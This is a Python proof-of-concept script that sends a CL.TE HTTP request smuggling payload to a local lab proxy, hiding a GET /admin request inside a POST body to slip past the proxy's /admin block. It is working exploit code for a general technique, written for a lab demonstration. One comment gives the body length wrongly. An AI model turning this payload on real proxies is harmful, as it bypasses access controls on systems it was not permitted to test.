"""
Proof of concept: HTTP Request Smuggling (CL.TE) against the lab proxy.

Sends ONE crafted request to front_proxy.py (port 9300). The proxy frames
it using Content-Length and believes it is forwarding exactly one request
to '/'. Hidden inside that body - invisible to the proxy's /admin block -
is a second, smuggled request for '/admin'. The backend, which prioritises
Transfer-Encoding, parses the chunked body as ending immediately, then
reads the smuggled bytes as a brand new request and serves the protected
/admin content.

Run this after starting backend_stub.py and front_proxy.py.
"""
import socket

HOST, PORT = "127.0.0.1", 9300

# Classic CL.TE smuggling payload. The proxy reads exactly 13 Content-Length
# bytes as the body of request #1 (POST /). Those 13 bytes are:
#   "0\r\n\r\nSMUGGLED"  -> looks like an empty chunked body plus junk, to a
# CL-based parser it's just inert bytes. To a TE/chunked-based parser
# (the backend), "0\r\n\r\n" terminates the body immediately - ending
# request #1 there - and "SMUGGLED" is left over as the start of a
# SECOND request on the same connection, which we complete into a full
# GET /admin request below.
smuggled_request = (
    b"GET /admin HTTP/1.1\r\n"
    b"Host: internal\r\n"
    b"Connection: close\r\n"
    b"\r\n"
)

body = b"0\r\n\r\n" + smuggled_request
request = (
    b"POST / HTTP/1.1\r\n"
    b"Host: medivulnx.local\r\n"
    b"Content-Length: " + str(len(body)).encode() + b"\r\n"
    b"Transfer-Encoding: chunked\r\n"
    b"\r\n" + body
)

print("Sending crafted request to the proxy (port 9300)...")
print("-" * 60)
print(request.decode(errors="replace"))
print("-" * 60)

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((HOST, PORT))
s.sendall(request)
s.settimeout(3)

received = b""
try:
    while True:
        chunk = s.recv(4096)
        if not chunk:
            break
        received += chunk
except socket.timeout:
    pass
s.close()

print("\nRaw bytes received back from the proxy:\n")
print(received.decode(errors="replace"))
print("-" * 60)

if b"ADMIN SECRET" in received:
    print("\n[CONFIRMED] Request smuggling succeeded: the proxy's /admin\n"
          "block was bypassed. The backend served the protected admin\n"
          "page content even though the proxy never saw a request for\n"
          "/admin on its own - it was smuggled inside what the proxy\n"
          "thought was the body of an innocent POST /.")
else:
    print("\n[NOT CONFIRMED] Expected ADMIN SECRET content was not found "
          "in the response.")
